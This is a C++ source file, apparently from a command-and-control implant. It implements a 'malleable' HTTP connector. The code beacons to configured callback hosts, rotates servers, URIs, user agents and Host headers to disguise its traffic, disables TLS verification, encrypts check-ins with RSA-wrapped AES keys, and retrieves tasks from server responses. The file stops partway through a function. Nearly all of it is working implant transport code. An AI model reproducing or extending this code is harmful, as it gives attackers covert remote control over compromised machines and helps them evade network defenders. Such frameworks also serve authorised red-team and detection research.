#include "ConnectorOpenMalleableHTTP.h"
#include "linux_compat.h"
#include "utils.h"
#include "Encoders.h"
#include "../openmalleable/openmalleable.h"
#include <gmpxx.h>
#include <limits.h>

extern "C" {
#define AES_init_ctx         ConnHTTP_AES_init_ctx
#define AES_init_ctx_iv      ConnHTTP_AES_init_ctx_iv
#define AES_ctx_set_iv       ConnHTTP_AES_ctx_set_iv
#define AES_ECB_encrypt      ConnHTTP_AES_ECB_encrypt
#define AES_ECB_decrypt      ConnHTTP_AES_ECB_decrypt
#define AES_CBC_encrypt_buffer ConnHTTP_AES_CBC_encrypt_buffer
#define AES_CBC_decrypt_buffer ConnHTTP_AES_CBC_decrypt_buffer
#define AES_CTR_xcrypt_buffer  ConnHTTP_AES_CTR_xcrypt_buffer
#include "../third_party/tiny-AES-c/aes.h"
#include "../third_party/tiny-AES-c/aes.c"
#undef AES_CTR_xcrypt_buffer
#undef AES_CBC_decrypt_buffer
#undef AES_CBC_encrypt_buffer
#undef AES_ECB_decrypt
#undef AES_ECB_encrypt
#undef AES_ctx_set_iv
#undef AES_init_ctx_iv
#undef AES_init_ctx
}


static BOOL _isdigest(char c)
{
	return c >= '0' && c <= '9';
}

static int _atoi(const char* str)
{
	int result = 0;
	int sign = 1;
	int index = 0;

	while (str[index] == ' ')
		index++;

	if (str[index] == '-' || str[index] == '+') {
		sign = (str[index] == '-') ? -1 : 1;
		index++;
	}

	while (_isdigest(str[index])) {
		int digit = str[index] - '0';
		if (result > (INT_MAX - digit) / 10)
			return (sign == 1) ? INT_MAX : INT_MIN;

		result = result * 10 + digit;
		index++;
	}
	return result * sign;
}

/// RSA encryption helper using GMP (replaces Windows TinyRSA::encrypt_bytes)

static bool rsa_encrypt_bytes(const unsigned char* input, unsigned int input_len,
                              const char* exponent_dec, const char* modulus_dec,
                              unsigned char* output, unsigned int output_len)
{
	if (!input || !exponent_dec || !modulus_dec || !output)
		return false;

	mpz_class base_val, exp_val, mod_val, result;

	if (mod_val.set_str(modulus_dec, 10) != 0)
		return false;
	if (exp_val.set_str(exponent_dec, 10) != 0)
		return false;

	mpz_import(base_val.get_mpz_t(), input_len, 1, 1, 0, 0, input);

	mpz_powm(result.get_mpz_t(), base_val.get_mpz_t(), exp_val.get_mpz_t(), mod_val.get_mpz_t());

	memset(output, 0, output_len);
	size_t count = 0;
	void* raw = mpz_export(NULL, &count, 1, 1, 0, 0, result.get_mpz_t());
	if (raw) {
		if (count <= output_len) {
			memcpy(output + (output_len - count), raw, count);
		} else {
			memcpy(output, (unsigned char*)raw + (count - output_len), output_len);
		}
		free(raw);
	}
	return true;
}

/// Crypto helpers

static void FillRandomBytes(BYTE* buffer, ULONG size)
{
	for (ULONG i = 0; i < size; i++)
		buffer[i] = (BYTE)(GenerateRandom32() & 0xff);
}

static BOOL Pkcs7Pad(BYTE* data, ULONG dataSize, BYTE** out, ULONG* outSize)
{
	ULONG pad = AES_BLOCKLEN - (dataSize % AES_BLOCKLEN);
	*outSize = dataSize + pad;
	*out = (BYTE*)MemAllocLocal(*outSize);
	if (!*out)
		return FALSE;
	if (data && dataSize)
		memcpy(*out, data, dataSize);
	for (ULONG i = dataSize; i < *outSize; i++)
		(*out)[i] = (BYTE)pad;
	return TRUE;
}

static BOOL Pkcs7Unpad(BYTE* data, ULONG dataSize, ULONG* outSize)
{
	if (!data || dataSize == 0 || (dataSize % AES_BLOCKLEN) != 0)
		return FALSE;
	BYTE pad = data[dataSize - 1];
	if (pad == 0 || pad > AES_BLOCKLEN || pad > dataSize)
		return FALSE;
	for (ULONG i = dataSize - pad; i < dataSize; i++) {
		if (data[i] != pad)
			return FALSE;
	}
	*outSize = dataSize - pad;
	return TRUE;
}

static BOOL BuildTransactionEnvelope(BYTE* plain, ULONG plainSize, BYTE* aesKey, CHAR* rsaN, CHAR* rsaE, BYTE** out, ULONG* outSize)
{
	if (!aesKey || !rsaN || !rsaE || !out || !outSize)
		return FALSE;

	BYTE iv[AES_BLOCKLEN] = {0};
	FillRandomBytes(iv, sizeof(iv));

	BYTE* padded = NULL;
	ULONG paddedSize = 0;
	if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
		return FALSE;

	struct AES_ctx aes;
	ConnHTTP_AES_init_ctx_iv(&aes, aesKey, iv);
	ConnHTTP_AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

	BYTE rsaBlock[512] = {0};
	if (!rsa_encrypt_bytes(aesKey, 16, rsaE, rsaN, rsaBlock, sizeof(rsaBlock))) {
		MemFreeLocal((LPVOID*)&padded, paddedSize);
		return FALSE;
	}

	*outSize = 5 + AES_BLOCKLEN + sizeof(rsaBlock) + paddedSize;
	*out = (BYTE*)MemAllocLocal(*outSize);
	if (!*out) {
		MemFreeLocal((LPVOID*)&padded, paddedSize);
		return FALSE;
	}

	ULONG offset = 0;
	(*out)[offset++] = 'O';
	(*out)[offset++] = 'M';
	(*out)[offset++] = 1;
	(*out)[offset++] = (BYTE)((sizeof(rsaBlock) >> 8) & 0xff);
	(*out)[offset++] = (BYTE)(sizeof(rsaBlock) & 0xff);
	memcpy(*out + offset, iv, AES_BLOCKLEN);
	offset += AES_BLOCKLEN;
	memcpy(*out + offset, rsaBlock, sizeof(rsaBlock));
	offset += sizeof(rsaBlock);
	memcpy(*out + offset, padded, paddedSize);

	memset(iv, 0, sizeof(iv));
	memset(rsaBlock, 0, sizeof(rsaBlock));
	MemFreeLocal((LPVOID*)&padded, paddedSize);
	return TRUE;
}

static BOOL EncryptTransactionData(BYTE* plain, ULONG plainSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
	if (!aesKey || !out || !outSize)
		return FALSE;

	BYTE iv[AES_BLOCKLEN] = {0};
	FillRandomBytes(iv, sizeof(iv));

	BYTE* padded = NULL;
	ULONG paddedSize = 0;
	if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
		return FALSE;

	struct AES_ctx aes;
	ConnHTTP_AES_init_ctx_iv(&aes, aesKey, iv);
	ConnHTTP_AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

	*outSize = AES_BLOCKLEN + paddedSize;
	*out = (BYTE*)MemAllocLocal(*outSize);
	if (!*out) {
		MemFreeLocal((LPVOID*)&padded, paddedSize);
		return FALSE;
	}
	memcpy(*out, iv, AES_BLOCKLEN);
	memcpy(*out + AES_BLOCKLEN, padded, paddedSize);
	memset(iv, 0, sizeof(iv));
	MemFreeLocal((LPVOID*)&padded, paddedSize);
	return TRUE;
}

static BOOL DecryptTransactionResponse(BYTE* response, ULONG responseSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
	if (!response || responseSize < AES_BLOCKLEN * 2 || ((responseSize - AES_BLOCKLEN) % AES_BLOCKLEN) != 0)
		return FALSE;

	ULONG cipherSize = responseSize - AES_BLOCKLEN;
	BYTE* plain = (BYTE*)MemAllocLocal(cipherSize);
	if (!plain)
		return FALSE;
	memcpy(plain, response + AES_BLOCKLEN, cipherSize);

	struct AES_ctx aes;
	ConnHTTP_AES_init_ctx_iv(&aes, aesKey, response);
	ConnHTTP_AES_CBC_decrypt_buffer(&aes, plain, cipherSize);

	ULONG plainSize = 0;
	if (!Pkcs7Unpad(plain, cipherSize, &plainSize)) {
		MemFreeLocal((LPVOID*)&plain, cipherSize);
		return FALSE;
	}
	*out = plain;
	*outSize = plainSize;
	return TRUE;
}

/// Curl callback helpers

static size_t CurlWriteCallback(void* contents, size_t size, size_t nmemb, void* userp)
{
	size_t totalSize = size * nmemb;
	ResponseBuffer* buf = (ResponseBuffer*)userp;

	BYTE* newData;
	if (buf->data) {
		newData = (BYTE*)MemReallocLocal(buf->data, buf->size + totalSize);
	} else {
		newData = (BYTE*)MemAllocLocal(totalSize);
	}
	if (!newData)
		return 0;

	buf->data = newData;
	memcpy(buf->data + buf->size, contents, totalSize);
	buf->size += totalSize;
	return totalSize;
}

static size_t CurlHeaderCallback(char* buffer, size_t size, size_t nitems, void* userdata)
{
	size_t totalSize = size * nitems;
	HeaderCollector* hc = (HeaderCollector*)userdata;

	// Skip HTTP status line
	if (totalSize >= 5 && buffer[0] == 'H' && buffer[1] == 'T' && buffer[2] == 'T' && buffer[3] == 'P' && buffer[4] == '/')
		return totalSize;

	// Skip empty lines
	if (totalSize <= 2)
		return totalSize;

	// Skip lines without ':'
	BOOL hasColon = FALSE;
	for (size_t i = 0; i < totalSize; i++) {
		if (buffer[i] == ':') { hasColon = TRUE; break; }
	}
	if (!hasColon)
		return totalSize;

	// Strip trailing \r\n
	size_t lineLen = totalSize;
	while (lineLen > 0 && (buffer[lineLen - 1] == '\r' || buffer[lineLen - 1] == '\n'))
		lineLen--;

	if (lineLen == 0)
		return totalSize;

	CHAR* lineCopy = (CHAR*)MemAllocLocal(lineLen + 1);
	if (!lineCopy)
		return totalSize;
	memcpy(lineCopy, buffer, lineLen);
	lineCopy[lineLen] = 0;

	hc->num_headers++;
	char** newHeaders = NULL;
	if (hc->headers) {
		newHeaders = (char**)MemReallocLocal(hc->headers, hc->num_headers * sizeof(char*));
	} else {
		newHeaders = (char**)MemAllocLocal(hc->num_headers * sizeof(char*));
	}

	if (newHeaders) {
		hc->headers = newHeaders;
		hc->headers[hc->num_headers - 1] = lineCopy;
	} else {
		hc->num_headers--;
		MemFreeLocal((LPVOID*)&lineCopy, lineLen + 1);
	}

	return totalSize;
}

static void FreeHeaderCollector(HeaderCollector* hc)
{
	if (!hc)
		return;
	if (hc->headers) {
		for (size_t i = 0; i < hc->num_headers; i++) {
			if (hc->headers[i]) {
				DWORD len = StrLenA(hc->headers[i]);
				MemFreeLocal((LPVOID*)&hc->headers[i], len + 1);
			}
		}
		MemFreeLocal((LPVOID*)&hc->headers, hc->num_headers * sizeof(char*));
	}
	hc->headers = NULL;
	hc->num_headers = 0;
}

/// URL and header helpers

static CHAR* BuildCurlUrl(BOOL useSsl, const CHAR* host, WORD port, const CHAR* uri)
{
	const char* scheme = useSsl ? "https://" : "http://";
	ULONG schemeLen = StrLenA((CHAR*)scheme);
	ULONG hostLen = StrLenA((CHAR*)host);
	ULONG uriLen = uri ? StrLenA((CHAR*)uri) : 0;

	CHAR portStr[6];
	int portLen = 0;
	WORD p = port;
	if (p == 0) {
		portStr[portLen++] = '0';
	} else {
		CHAR temp[6];
		int tempIdx = 0;
		while (p > 0) {
			temp[tempIdx++] = '0' + (p % 10);
			p /= 10;
		}
		for (int i = tempIdx - 1; i >= 0; i--)
			portStr[portLen++] = temp[i];
	}
	portStr[portLen] = 0;

	ULONG totalLen = schemeLen + hostLen + 1 + portLen + uriLen + 1;
	CHAR* url = (CHAR*)MemAllocLocal(totalLen);
	if (!url) return NULL;

	ULONG off = 0;
	memcpy(url + off, scheme, schemeLen); off += schemeLen;
	memcpy(url + off, host, hostLen); off += hostLen;
	url[off++] = ':';
	memcpy(url + off, portStr, portLen); off += portLen;
	if (uri && uriLen > 0) {
		memcpy(url + off, uri, uriLen);
		off += uriLen;
	}
	url[off] = 0;
	return url;
}

static struct curl_slist* ParseCrlfHeadersToSlist(const CHAR* headerStr, struct curl_slist* list)
{
	if (!headerStr) return list;
	const CHAR* cursor = headerStr;
	while (*cursor) {
		const CHAR* lineEnd = cursor;
		while (*lineEnd && *lineEnd != '\r' && *lineEnd != '\n')
			lineEnd++;
		ULONG lineLen = (ULONG)(lineEnd - cursor);
		if (lineLen > 0) {
			CHAR* line = (CHAR*)MemAllocLocal(lineLen + 1);
			if (line) {
				memcpy(line, cursor, lineLen);
				line[lineLen] = 0;
				list = curl_slist_append(list, line);
				MemFreeLocal((LPVOID*)&line, lineLen + 1);
			}
		}
		cursor = lineEnd;
		while (*cursor == '\r' || *cursor == '\n')
			cursor++;
	}
	return list;
}

static void BuildHostHeader(CHAR* outBuf, ULONG outBufSize, const CHAR* hostHeader, BOOL useSsl, WORD port)
{
	ULONG hhLen = StrLenA((CHAR*)hostHeader);
	BOOL hasPort = FALSE;
	for (ULONG i = 0; i < hhLen; i++) {
		if (hostHeader[i] == ':') { hasPort = TRUE; break; }
	}

	ULONG off = 0;
	outBuf[off++] = 'H'; outBuf[off++] = 'o'; outBuf[off++] = 's';
	outBuf[off++] = 't'; outBuf[off++] = ':'; outBuf[off++] = ' ';
	memcpy(outBuf + off, hostHeader, hhLen); off += hhLen;

	if (!hasPort) {
		if ((useSsl && port != 443) || (!useSsl && port != 80)) {
			outBuf[off++] = ':';
			CHAR portStr[6];
			int portLen = 0;
			WORD p = port;
			if (p == 0) {
				portStr[portLen++] = '0';
			} else {
				CHAR temp[6];
				int tempIdx = 0;
				while (p > 0) {
					temp[tempIdx++] = '0' + (p % 10);
					p /= 10;
				}
				for (int i = tempIdx - 1; i >= 0; i--)
					portStr[portLen++] = temp[i];
			}
			portStr[portLen] = 0;
			memcpy(outBuf + off, portStr, portLen);
			off += portLen;
		}
	}
	outBuf[off] = 0;
}

static void SetupCurlCommon(CURL* curl, BOOL useSsl, const CHAR* proxyUrl,
                            const CHAR* proxyUsername, const CHAR* proxyPassword,
                            BYTE proxyType)
{
	if (useSsl) {
		curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
		curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
	}

	if (proxyType != PROXY_TYPE_NONE && proxyUrl) {
		curl_easy_setopt(curl, CURLOPT_PROXY, proxyUrl);
		if (proxyUsername) {
			curl_easy_setopt(curl, CURLOPT_PROXYUSERNAME, proxyUsername);
			if (proxyPassword)
				curl_easy_setopt(curl, CURLOPT_PROXYPASSWORD, proxyPassword);
		}
	}
}

/// curl initialization flag

static bool g_curl_initialized = false;

/// Class implementation

void* ConnectorOpenMalleableHTTP::operator new(size_t sz)
{
	void* p = MemAllocLocal(sz);
	return p;
}

void ConnectorOpenMalleableHTTP::operator delete(void* p) noexcept
{
	MemFreeLocal(&p, sizeof(ConnectorOpenMalleableHTTP));
}

ConnectorOpenMalleableHTTP::ConnectorOpenMalleableHTTP()
{
	if (!g_curl_initialized) {
		curl_global_init(CURL_GLOBAL_DEFAULT);
		g_curl_initialized = true;
	}
}

BOOL ConnectorOpenMalleableHTTP::SetProfile(void* profilePtr, BYTE* beat, ULONG beatSize)
{
	ProfileHTTP profile = *(ProfileHTTP*)profilePtr;

	this->beat_size = beatSize;
	this->beat_data = (BYTE*)MemAllocLocal(beatSize);
	if (!this->beat_data)
		return FALSE;
	memcpy(this->beat_data, beat, beatSize);

	this->server_count   = profile.servers_count;
	this->server_address = (CHAR**)profile.servers;
	this->server_ports   = profile.ports;
	this->ssl            = profile.use_ssl;
	this->hh_count       = profile.hh_count;
	this->host_headers   = (CHAR**)profile.host_headers;
	this->rotation_mode  = profile.rotation_mode;
	this->proxy_type     = profile.proxy_type;
	this->proxy_username = (CHAR*)profile.proxy_username;
	this->proxy_password = (CHAR*)profile.proxy_password;
	this->rsa_public_n   = (CHAR*)profile.rsa_public_n;
	this->rsa_public_e   = (CHAR*)profile.rsa_public_e;

	if (profile.malleable_profile_text && profile.malleable_profile_text[0]) {
		this->m_profile = malleable_profile_parse((const char*)profile.malleable_profile_text);
		if (!this->m_profile)
			return FALSE;
		this->use_malleable = TRUE;
	} else {
		this->use_malleable = FALSE;
		this->m_profile = NULL;

		LPSTR encBeat = b64_encode(beat, beatSize);

		ULONG enc_beat_length = StrLenA(encBeat);
		ULONG param_length    = StrLenA((CHAR*)profile.parameter);
		ULONG headers_length  = StrLenA((CHAR*)profile.http_headers);

		CHAR* HttpHeaders = (CHAR*)MemAllocLocal(param_length + enc_beat_length + headers_length + 5);
		memcpy(HttpHeaders, profile.http_headers, headers_length);
		ULONG index = headers_length;
		memcpy(HttpHeaders + index, profile.parameter, param_length);
		index += param_length;
		HttpHeaders[index++] = ':';
		HttpHeaders[index++] = ' ';
		memcpy(HttpHeaders + index, encBeat, enc_beat_length);
		index += enc_beat_length;
		HttpHeaders[index++] = '\r';
		HttpHeaders[index++] = '\n';
		HttpHeaders[index++] = 0;

		memset(encBeat, 0, enc_beat_length);
		MemFreeLocal((LPVOID*)&encBeat, enc_beat_length + 1);

		this->headers        = HttpHeaders;
		this->http_method    = (CHAR*)profile.http_method;
		this->uri_count      = profile.uri_count;
		this->uris           = (CHAR**) profile.uris;
		this->ua_count       = profile.ua_count;
		this->user_agents    = (CHAR**) profile.user_agents;
		this->ans_size       = profile.ans_size;
		this->ans_pre_size   = profile.ans_pre_size;
	}

	if (this->proxy_type != PROXY_TYPE_NONE && profile.proxy_host != NULL) {
		ULONG hostLen = StrLenA((CHAR*)profile.proxy_host);
		WORD port = profile.proxy_port;
		CHAR portStr[6];
		int portIdx = 0;
		if (port == 0) {
			portStr[portIdx++] = '0';
		}
		else {
			CHAR temp[6];
			int tempIdx = 0;
			while (port > 0) {
				temp[tempIdx++] = '0' + (port % 10);
				port /= 10;
			}
			for (int i = tempIdx - 1; i >= 0; i--) {
				portStr[portIdx++] = temp[i];
			}
		}
		portStr[portIdx] = 0;

		ULONG prefixLen = 0;
		if (this->proxy_type == PROXY_TYPE_HTTPS) {
			prefixLen = 8;
		}
		this->proxy_url = (CHAR*)MemAllocLocal(prefixLen + hostLen + 1 + portIdx + 1);
		ULONG idx = 0;
		if (this->proxy_type == PROXY_TYPE_HTTPS) {
			this->proxy_url[idx++] = 'h';
			this->proxy_url[idx++] = 't';
			this->proxy_url[idx++] = 't';
			this->proxy_url[idx++] = 'p';
			this->proxy_url[idx++] = 's';
			this->proxy_url[idx++] = ':';
			this->proxy_url[idx++] = '/';
			this->proxy_url[idx++] = '/';
		}
		memcpy(this->proxy_url + idx, profile.proxy_host, hostLen);
		idx += hostLen;
		this->proxy_url[idx++] = ':';
		memcpy(this->proxy_url + idx, portStr, portIdx + 1);
	}

	return TRUE;
}

void ConnectorOpenMalleableHTTP::SendData(BYTE* data, ULONG data_size)
{
	if (this->use_malleable) {
		SendDataMalleable(data, data_size);
		return;
	}
	SendDataLegacy(data, data_size);
}

void ConnectorOpenMalleableHTTP::RotateIndices()
{
	if (this->rotation_mode == ROTATION_MODE_RANDOM) {
		if (!this->use_malleable) {
			this->uri_index = GenerateRandom32() % this->uri_count;
			this->ua_index = GenerateRandom32() % this->ua_count;
		}
		this->server_index = GenerateRandom32() % this->server_count;
		if (this->hh_count > 0)
			this->hh_index = GenerateRandom32() % this->hh_count;
	} else {
		if (!this->use_malleable) {
			this->uri_index = (this->uri_index + 1) % this->uri_count;
			this->ua_index = (this->ua_index + 1) % this->ua_count;
		}
		this->server_index = (this->server_index + 1) % this->server_count;
		if (this->hh_count > 0)
			this->hh_index = (this->hh_index + 1) % this->hh_count;
	}
}

void ConnectorOpenMalleableHTTP::SendDataMalleable(BYTE* data, ULONG data_size)
{
	this->recvSize = 0;
	this->recvData = 0;

	if (!this->m_profile || !this->beat_data || !this->beat_size)
		return;

	malleable_profile_t* profile = (malleable_profile_t*)this->m_profile;
	malleable_http_request_t* request = NULL;
	malleable_error_t buildErr;
	BOOL isPost = (data != NULL && data_size > 0);

	if (isPost) {
		buildErr = malleable_build_post_request(profile, NULL, this->beat_data, this->beat_size, data, data_size, &request);
	} else {
		buildErr = malleable_build_get_request(profile, NULL, this->beat_data, this->beat_size, &request);
	}

	if (buildErr != MALLEABLE_SUCCESS || !request)
		return;

	ULONG attempt = 0;
	BOOL connected = FALSE;

	while (!connected && attempt < this->server_count) {
		const char* userAgent = (profile->useragent && profile->useragent[0]) ? profile->useragent : "Mozilla/5.0";

		CHAR* url = BuildCurlUrl(this->ssl, this->server_address[this->server_index],
		                         this->server_ports[this->server_index], request->uri);
		if (!url) {
			attempt++;
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
			continue;
		}

		CURL* curl = curl_easy_init();
		if (!curl) {
			ULONG urlLen = StrLenA(url);
			MemFreeLocal((LPVOID*)&url, urlLen + 1);
			attempt++;
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
			continue;
		}

		curl_easy_setopt(curl, CURLOPT_URL, url);
		curl_easy_setopt(curl, CURLOPT_USERAGENT, userAgent);
		SetupCurlCommon(curl, this->ssl, this->proxy_url, this->proxy_username,
		                this->proxy_password, this->proxy_type);

		// Build header list from malleable request headers
		struct curl_slist* headerList = NULL;
		for (size_t i = 0; i < request->num_headers; i++) {
			headerList = curl_slist_append(headerList, request->headers[i]);
		}

		// Host header override
		if (this->hh_count > 0) {
			CHAR hostBuf[512] = {0};
			BuildHostHeader(hostBuf, sizeof(hostBuf),
			                this->host_headers[this->hh_index],
			                this->ssl,
			                this->server_ports[this->server_index]);
			headerList = curl_slist_append(headerList, hostBuf);
		}

		if (headerList)
			curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headerList);

		// Set method and body
		curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, request->method);
		if (request->body && request->body_len > 0) {
			curl_easy_setopt(curl, CURLOPT_POSTFIELDS, request->body);
			curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long)request->body_len);
		}

		// Response collection
		ResponseBuffer respBody = {NULL, 0};
		HeaderCollector respHeaders = {NULL, 0};
		curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, CurlWriteCallback);
		curl_easy_setopt(curl, CURLOPT_WRITEDATA, &respBody);
		curl_easy_setopt(curl, CURLOPT_HEADERFUNCTION, CurlHeaderCallback);
		curl_easy_setopt(curl, CURLOPT_HEADERDATA, &respHeaders);

		CURLcode res = curl_easy_perform(curl);

		if (res == CURLE_OK) {
			long httpCode = 0;
			curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &httpCode);
			if (httpCode == 200) {
				connected = TRUE;

				if (!isPost) {
					malleable_http_response_t resp;
					memset(&resp, 0, sizeof(resp));
					resp.status_code = 200;
					resp.headers = respHeaders.headers;
					resp.num_headers = respHeaders.num_headers;
					resp.body = respBody.data;
					resp.body_len = respBody.size;

					uint8_t* tasks = NULL;
					size_t tasks_len = 0;
					const char* variant = malleable_find_variant_for_uri(
						profile->http_get_transactions,
						profile->num_http_get,
						request->uri
					);
					if (malleable_parse_get_response(profile, variant, &resp, &tasks, &tasks_len) == MALLEABLE_SUCCESS && tasks && tasks_len > 0) {
						this->recvData = (BYTE*)MemAllocLocal((ULONG)tasks_len);
						if (this->recvData) {
							memcpy(this->recvData, tasks, tasks_len);
							this->recvSize = (int)tasks_len;
						}
						memset(tasks, 0, tasks_len);
						free(tasks);
					}

					// Ownership of headers/body stays with respHeaders/respBody
					// Don't let the resp struct free them; we handle cleanup below
					resp.headers = NULL;
					resp.num_headers = 0;
					resp.body = NULL;
					resp.body_len = 0;
				}
			}
		}

		// Cleanup
		if (headerList)
			curl_slist_free_all(headerList);
		curl_easy_cleanup(curl);

		ULONG urlLen = StrLenA(url);
		MemFreeLocal((LPVOID*)&url, urlLen + 1);

		if (respBody.data)
			MemFreeLocal((LPVOID*)&respBody.data, respBody.size);
		FreeHeaderCollector(&respHeaders);

		attempt++;
		if (!connected) {
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
		}

		if (connected && this->rotation_mode != ROTATION_MODE_FALLBACK)
			RotateIndices();
	}

	malleable_http_request_free(request);
}

void ConnectorOpenMalleableHTTP::SendDataLegacy(BYTE* data, ULONG data_size)
{
	this->recvSize = 0;
	this->recvData = 0;

	ULONG attempt = 0;
	BOOL  connected = FALSE;

	while (!connected && attempt < this->server_count) {

		CHAR* currentUA = this->user_agents[this->ua_index];
		CHAR* currentUri = this->uris[this->uri_index];

		CHAR* url = BuildCurlUrl(this->ssl, this->server_address[this->server_index],
		                         this->server_ports[this->server_index], currentUri);
		if (!url) {
			attempt++;
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
			continue;
		}

		CURL* curl = curl_easy_init();
		if (!curl) {
			ULONG urlLen = StrLenA(url);
			MemFreeLocal((LPVOID*)&url, urlLen + 1);
			attempt++;
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
			continue;
		}

		curl_easy_setopt(curl, CURLOPT_URL, url);
		curl_easy_setopt(curl, CURLOPT_USERAGENT, currentUA);
		SetupCurlCommon(curl, this->ssl, this->proxy_url, this->proxy_username,
		                this->proxy_password, this->proxy_type);

		// Build header list from CRLF-separated headers string
		struct curl_slist* headerList = NULL;
		headerList = ParseCrlfHeadersToSlist(this->headers, headerList);

		// Host header override
		if (this->hh_count > 0) {
			CHAR hostBuf[512] = {0};
			BuildHostHeader(hostBuf, sizeof(hostBuf),
			                this->host_headers[this->hh_index],
			                this->ssl,
			                this->server_ports[this->server_index]);
			headerList = curl_slist_append(headerList, hostBuf);
		}

		if (headerList)
			curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headerList);

		// Set method and body
		curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, this->http_method);
		if (data && data_size > 0) {
			curl_easy_setopt(curl, CURLOPT_POSTFIELDS, data);
			curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long)data_size);
		}

		// Response collection
		ResponseBuffer respBody = {NULL, 0};
		curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, CurlWriteCallback);
		curl_easy_setopt(curl, CURLOPT_WRITEDATA, &respBody);

		CURLcode res = curl_easy_perform(curl);

		if (res == CURLE_OK) {
			long httpCode = 0;
			curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &httpCode);
			if (httpCode == 200) {
				connected = TRUE;

				if (respBody.data && respBody.size > 0) {
					this->recvSize = (int)respBody.size;
					this->recvData = respBody.data;
					respBody.data = NULL;
					respBody.size = 0;
				}
			}
		}

		// Cleanup
		if (headerList)
			curl_slist_free_all(headerList);
		curl_easy_cleanup(curl);

		ULONG urlLen = StrLenA(url);
		MemFreeLocal((LPVOID*)&url, urlLen + 1);

		if (respBody.data)
			MemFreeLocal((LPVOID*)&respBody.data, respBody.size);

		attempt++;
		if (!connected) {
			if (this->rotation_mode == ROTATION_MODE_FALLBACK)
				this->server_index = (this->server_index + 1) % this->server_count;
			else
				RotateIndices();
		}

		if (connected && this->rotation_mode != ROTATION_MODE_FALLBACK)
			RotateIndices();
	}
}

BYTE* ConnectorOpenMalleableHTTP::RecvData()
{
	if (this->recvData) {
		if (this->use_malleable)
			return this->recvData;
		return this->recvData + this->ans_pre_size;
	}
	return NULL;
}

int ConnectorOpenMalleableHTTP::RecvSize()
{
	if (!this->recvData)
		return 0;
	if (this->use_malleable)
		return this->recvSize;
	if (this->recvSize < (int)this->ans_size)
		return 0;

	return this->recvSize - this->ans_size;
}

void ConnectorOpenMalleableHTTP::RecvClear()
{
	if (this->recvData) {
		if (this->recvSize > 0)
			memset(this->recvData, 0, this->recvSize);
		MemFreeLocal((LPVOID*)&this->recvData, this->recvSize);
		this->recvData = NULL;
	}
	this->recvSize = 0;
}

void ConnectorOpenMalleableHTTP::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	BYTE* encryptedBeat = NULL;
	ULONG encryptedBeatSize = 0;
	BYTE* innerData = NULL;
	ULONG innerDataSize = 0;
	BYTE* encryptedData = NULL;
	ULONG encryptedDataSize = 0;

	if (!BuildTransactionEnvelope(this->beat_data, this->beat_size, sessionKey, this->rsa_public_n, this->rsa_public_e, &encryptedBeat, &encryptedBeatSize))
		goto cleanup;

	if (plainData && plainSize > 0) {
		if (!EncryptTransactionData(plainData, plainSize, sessionKey, &innerData, &innerDataSize))
			goto cleanup;
		if (!EncryptTransactionData(innerData, innerDataSize, sessionKey, &encryptedData, &encryptedDataSize))
			goto cleanup;
	}

	if (this->use_malleable) {
		BYTE* oldBeat = this->beat_data;
		ULONG oldBeatSize = this->beat_size;
		this->beat_data = encryptedBeat;
		this->beat_size = encryptedBeatSize;
		this->SendData(encryptedData, encryptedDataSize);
		this->beat_data = oldBeat;
		this->beat_size = oldBeatSize;
	}
	else {
		this->SendData(encryptedData, encryptedDataSize);
	}

	if (this->recvSize > 0 && this->recvData) {
		int dataSize = this->RecvSize();
		BYTE* dataPtr = this->RecvData();
		BYTE* outerResponse = NULL;
		ULONG outerResponseSize = 0;
		BYTE* plainResponse = NULL;
		ULONG plainResponseSize = 0;
		if (dataSize > 0 && dataPtr && DecryptTransactionResponse(dataPtr, (ULONG)dataSize, sessionKey, &outerResponse, &outerResponseSize)) {
			if (outerResponseSize > 0 && !DecryptTransactionResponse(outerResponse, outerResponseSize, sessionKey, &plainResponse, &plainResponseSize)) {
				MemFreeLocal((LPVOID*)&outerResponse, outerResponseSize);
				this->RecvClear();
				goto cleanup;
			}
			MemFreeLocal((LPVOID*)&outerResponse, outerResponseSize);
			this->RecvClear();
			this->recvData = plainResponse;
			this->recvSize = (int)plainResponseSize;
		}
		else {
			this->RecvClear();
		}
	}

cleanup:
	if (encryptedBeat)
		MemFreeLocal((LPVOID*)&encryptedBeat, encryptedBeatSize);
	if (innerData)
		MemFreeLocal((LPVOID*)&innerData, innerDataSize);
	if (encryptedData)
		MemFreeLocal((LPVOID*)&encryptedData, encryptedDataSize);
}

void ConnectorOpenMalleableHTTP::UpdateSessionKey(BYTE* sessionKey)
{
	if (!sessionKey || !this->beat_data || this->beat_size < 64)
		return;
	memcpy(this->beat_data + 48, sessionKey, 16);
}

BOOL ConnectorOpenMalleableHTTP::HostsList(Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (this->server_count == 0) {
		outPacker->Pack8(TRUE);
		outPacker->PackStringA((LPSTR)"No callback hosts configured\n");
		return TRUE;
	}

	CHAR buf[4096] = { 0 };
